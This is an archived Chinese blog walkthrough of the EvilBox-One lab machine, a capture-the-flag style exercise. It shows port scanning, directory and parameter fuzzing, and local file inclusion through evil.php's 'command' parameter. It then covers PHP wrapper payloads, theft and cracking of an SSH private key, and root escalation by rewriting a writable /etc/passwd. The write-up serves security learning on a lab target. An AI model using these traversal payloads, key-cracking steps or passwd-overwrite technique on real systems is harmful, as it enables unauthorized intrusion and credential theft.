---
title: EvilBox_One
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2024/02/08/EvilBox-One
published_at: '2024-02-08'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: 环境搭建12渗透机:192.168.50.216靶机:192.168.50.51 端口探针1nmap -p- 192.168.50.51 服务探针1nmap -p22,80 -sV 192.168.50.51 12ssh与http
  ssh爆破 没有爆破出来http 是一个apache的首页页面 1发现没有什么可利用 需...
license: 版权归原作者所有
content_hash: sha256:2b14dd42a133f2f03b5324e6567d7b9c454c2b46f593654b67e2ee08abffa2cc
---

> **原文标题**：EvilBox_One
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2024/02/08/EvilBox-One>
> **发布日期**：2024-02-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境搭建

```
渗透机:192.168.50.216
靶机:192.168.50.51
```

## 端口探针

```
nmap -p- 192.168.50.51
```

![image-20240208174329629](./images/01.webp)

## 服务探针

```
nmap -p22,80 -sV 192.168.50.51
```

![image-20240208174506957](./images/02.webp)

```
ssh与http  ssh爆破  没有爆破出来
http  是一个apache的首页页面
```

![image-20240209005833017](./images/03.webp)

```
发现没有什么可利用  需要进行其他的信息收集
```

## 目录爆破(gobuster)

> 使用了新的一个工具gobuster
>
> 主要是利用了kali自带的一个字典(接下来会说这个字典的强大)

```
gobuster dir -u http://192.168.50.51 -w /usr/share/seclists/Discovery/Web-Content/directory-list-1.0.txt -x txt,php,html,jsp
```

![image-20240208180122061](./images/04.webp)

```
依次跳转
robots.txt 只有 Hello H4x0r
访问/secret/ 发现也没有什么回显
继续跟随着目录继续爆
```

```
gobuster dir -u http://192.168.50.51/secret/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-1.0.txt -x txt,php,html,jsp
```

![image-20240208202034695](./images/05.webp)

```
在/secret/  发现了evil.php
```

> /usr/share/seclists/Discovery/Web-Content/directory-list-1.0.txt
>
> (kali自带) 我曾使用dirb，dirsearch默认字典没有跑出evil.php

```
在evil.php  返回还是空白页面
php作为服务器语言  可以尝试参数爆破
```

![image-20240209005700722](./images/06.webp)

## 参数爆破

> 可以bp联合爆破
>
> 亦可以使用ffuf

```
字典选择：
/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt
```

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:PARAM -w val.txt:VAL -u http://192.168.50.51/secret/evil.php?PARAM=VAL -fs 0
一开始 val.txt 是自己添加的一些字符
```

![image-20240209010005363](./images/07.webp)

## 文件包含

> -fs 0 //屏蔽结果为0的结果
>
> 之所以选择../index.html 是因为我们已知原本首页是apache起始页面
>
> 且当前运行的位置在/secret/目录

```
发现 上面未果  尝试文件包含
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://192.168.50.51/secret/evil.php?FUZZ=../index.html -fs 0
```

![image-20240208224457005](./images/08.webp)

```
发现爆破出参数为command
```

### 本地文件包含

![image-20240209010552331](./images/09.webp)

### 远程文件包含

```
在渗透机上写webshell
然后使用文件包含点去包含渗透机
```

![image-20240208232127580](./images/10.webp)

> 并没有执行webshell，想来靶机没有开启远程包含（就当一个思路点记录下来了）

### PHP封装器

```
使用PHP伪协议
php://filter/convert.base64-encode/resource=evil.php
```

![image-20240208231343530](./images/11.webp)

```
可以尝试本地写入webshell
php://input      POST部分去执行php命令
或者data伪协议去写入webshell
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2b
```

![image-20240209010659097](./images/12.webp)

> 都失败了，想来没有写入的权限

## SSH公钥登录

![image-20240208234313230](./images/13.webp)

```
根据/etc/passwd文件 我们可知mowree我们是可以登陆的
我们可以尝试的ssh爆破 或者进行其他操作
```

```
ssh mowree@192.168.50.51 -v
-v 打印详细信息
```

![image-20240209011106250](./images/14.webp)

```
发现登陆mowree 有两种方式
```

```
我们可以根据文件包含去尝试获取公私钥
ssh公私钥 默认在用户家目录/.ssh/下
故：
../../../../../../home/mowree/.ssh/authorized_keys  远程服务器登陆的公钥
../../../../../../home/mowree/.ssh/id_rsa
```

![image-20240208235335533](./images/15.webp)

> 有此文件 说明存在ssh公钥登陆 且说明加密算法为rsa

![image-20240208235452132](./images/16.webp)

```
得到私钥
```

> 小插曲

![image-20240209013221304](./images/17.webp)

![image-20240209012353952](./images/18.webp)

```
同样是复制id_rsa然后尝试登陆  使用root与普通用户爆出来的错误不一样
```

> 一开始想着以为是root用户和普通用户导致的问题
>
> 报错是ssh“权限太开放” 想来还是chmod 777 给的权限太高了

![image-20240209001159774](./images/19.webp)

> Enter passphrase for key ‘id_rsa’
>
> 发现私钥中仍然有 passphrase

```
可以尝试hashcat，john爆破
```

### john爆破passphrase

```
ssh2john id_rsa > hash
john hash --wordlist=/usr/share/wordlists/rockyou.txt 是
/usr/share/wordlists/rockyou.txt 是 kali自带超大字典
```

![image-20240209002448687](./images/20.webp)

![image-20240209002533252](./images/21.webp)

```
成功登陆进mowree 且获取到第一个flag
```

## 提权

```
find / -perm -4000 2>/dev/null
寻找特殊权限位
find / -perm -2000 2>/dev/null
```

![image-20240209003123544](./images/22.webp)

```
发现没有可利用点
```

```
find / writeable 2>/dev/null
寻找可写文件
数量很多
小tips: /proc/ 、/run/ 、 /sys/  可以过滤掉
```

![image-20240209004032504](./images/23.webp)

```
发现/etc/passwd 可写
```

![image-20240209004110097](./images/24.webp)

![image-20240209012027579](./images/25.webp)

```
密文可以使用 openssl 生成
openssl passwd -1 123
```

![image-20240209012114025](./images/26.webp)

```
su root
使用密码123即可成功提权且获得了第二个flag
```
